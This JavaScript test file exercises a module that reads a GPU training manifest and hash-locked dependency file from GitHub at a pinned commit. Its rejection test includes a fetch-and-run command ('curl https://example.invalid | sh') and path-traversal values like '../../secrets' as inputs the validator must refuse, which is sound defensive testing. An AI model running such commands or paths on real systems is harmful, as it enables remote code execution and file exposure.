import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import test from "node:test";
import { readPublicTrainingContract, readTrainingSourceContract } from "./training_contract.js";

const repository = "owner/project";
const commit = "a".repeat(40);
const manifest = {
  schema_version: 1,
  task: "train",
  entrypoint: "src/train.py",
  python_version: "3.12",
  dependencies_lock: "requirements.lock",
  gpu_profiles: ["T4", "L4"],
  outputs: ["checkpoints", "metrics.json"],
};
const lockBytes = Buffer.from(`torch==2.0.0 --hash=sha256:${"a".repeat(64)}\n`);

function responseFor(value, status = 200) {
  const content = Buffer.from(JSON.stringify(value));
  return new Response(JSON.stringify({ type: "file", path: ".gpu-control/experiment.json",
    encoding: "base64", size: content.byteLength, content: content.toString("base64") }), { status });
}

function fileResponse(path, bytes, status = 200) {
  return new Response(JSON.stringify({ type: "file", path, encoding: "base64",
    size: bytes.byteLength, content: Buffer.from(bytes).toString("base64") }), { status });
}

test("reads a strict experiment manifest at the registered immutable commit", async () => {
  let requested;
  const result = await readPublicTrainingContract(repository, commit, async (url, options) => {
    const parsed = new URL(url);
    requested ??= [];
    requested.push({ url: parsed, options });
    return parsed.pathname.endsWith("requirements.lock")
      ? fileResponse("requirements.lock", lockBytes)
      : responseFor(manifest);
  });
  assert.equal(requested.length, 2);
  assert.equal(requested[0].url.origin, "https://api.github.com");
  assert.equal(requested[0].url.pathname, "/repos/owner/project/contents/.gpu-control/experiment.json");
  assert.equal(requested[1].url.pathname, "/repos/owner/project/contents/requirements.lock");
  assert.equal(requested[1].url.searchParams.get("ref"), commit);
  assert.equal(requested[1].options.redirect, "error");
  assert.equal(result.repository, repository);
  assert.equal(result.commit, commit);
  assert.equal(result.execution_available, false);
  assert.equal(result.execution_blocking_reason, "CUSTOM_TRAINING_RUNTIME_NOT_CONNECTED");
  assert.equal(result.readiness.ready, false);
  assert.deepEqual(result.readiness.checks, {
    immutable_source: true, entrypoint: true, supported_python: true,
    dependency_lock_path: true, dependency_lock_present_at_commit: true,
    dependency_lock_has_exact_versions_and_hashes: true, supported_gpu_profile: true,
    checkpoint_output: true, metrics_output: true,
  });
  assert.equal(result.dependency_lock.sha256, createHash("sha256").update(lockBytes).digest("hex"));
  assert.ok(result.readiness.missing.includes("reviewed_runtime_image_and_provider_quote"));
  assert.deepEqual(result.manifest, manifest);
});

test("source contract validates pinned inputs without imposing a provider runtime profile", async () => {
  const result = await readTrainingSourceContract(repository, commit, async (url) =>
    new URL(url).pathname.endsWith("requirements.lock")
      ? fileResponse("requirements.lock", lockBytes) : responseFor(manifest));
  assert.equal(result.repository, repository);
  assert.equal(result.commit, commit);
  assert.deepEqual(result.manifest, manifest);
  assert.equal(result.dependency_lock.sha256, createHash("sha256").update(lockBytes).digest("hex"));
  assert.deepEqual(Buffer.from(result.dependency_lock.bytes), lockBytes);
  assert.equal(result.source_readiness.ready, true);
  assert.deepEqual(result.source_readiness.missing, []);
  assert.equal("readiness" in result, false);
  assert.equal("execution_available" in result, false);
});

test("uses a short-lived GitHub installation token only for the selected repository reads", async () => {
  const token = "installation-token-must-not-leak";
  const requests = [];
  const result = await readPublicTrainingContract(repository, commit, async (url, options) => {
    requests.push({ url: new URL(url), options });
    return requests.length === 1 ? responseFor(manifest) : fileResponse("requirements.lock", lockBytes);
  }, token);
  assert.equal(requests.length, 2);
  for (const request of requests) {
    assert.equal(request.url.origin, "https://api.github.com");
    assert.equal(request.options.headers.authorization, `Bearer ${token}`);
    assert.equal(request.options.redirect, "error");
  }
  assert.equal(JSON.stringify(result).includes(token), false);
});

test("rejects untrusted manifest instructions and unsafe paths", async () => {
  for (const changed of [
    { ...manifest, shell: "curl https://example.invalid | sh" },
    { ...manifest, entrypoint: "../outside.py" },
    { ...manifest, dependencies_lock: "../requirements.lock" },
    { ...manifest, gpu_profiles: ["T4", "T4"] },
    { ...manifest, outputs: ["../../secrets"] },
    { ...manifest, outputs: ["checkpoints", "metrics.json", "artifacts/*.csv"] },
  ]) {
    await assert.rejects(readPublicTrainingContract(repository, commit,
      async () => responseFor(changed)), { message: "TRAINING_EXPERIMENT_MANIFEST_INVALID" });
  }
});

test("bounds manifest size and reports a missing contract without treating it as executable", async () => {
  await assert.rejects(readPublicTrainingContract(repository, commit, async () =>
    new Response("{}", { status: 404 })), { message: "TRAINING_EXPERIMENT_MANIFEST_NOT_FOUND" });
  const oversized = Buffer.alloc(9000, 0x41);
  await assert.rejects(readPublicTrainingContract(repository, commit, async () =>
    new Response(JSON.stringify({ type: "file", path: ".gpu-control/experiment.json",
      encoding: "base64", size: oversized.length, content: oversized.toString("base64") }))),
  { message: "TRAINING_EXPERIMENT_MANIFEST_TOO_LARGE" });
});

test("maps malformed UTF-8 manifest bytes to the stable manifest error", async () => {
  const bytes = Uint8Array.of(0xff, 0xfe);
  const response = new Response(JSON.stringify({ type: "file", path: ".gpu-control/experiment.json",
    encoding: "base64", size: bytes.byteLength, content: Buffer.from(bytes).toString("base64") }));
  await assert.rejects(readTrainingSourceContract(repository, commit, async () => response),
    { message: "TRAINING_EXPERIMENT_MANIFEST_INVALID" });
});

test("strictly decodes hash-locked dependency bytes before validating requirements", async () => {
  const invalidLock = Uint8Array.of(0xff);
  const result = await readTrainingSourceContract(repository, commit, async (url) =>
    new URL(url).pathname.endsWith("requirements.lock")
      ? fileResponse("requirements.lock", invalidLock) : responseFor(manifest));
  assert.equal(result.source_readiness.ready, false);
  assert.equal(result.source_readiness.checks.dependency_lock_present_at_commit, true);
  assert.deepEqual(result.source_readiness.missing, ["dependency_lock_has_exact_versions_and_hashes"]);
  assert.equal(result.dependency_lock.size_bytes, invalidLock.byteLength);
});
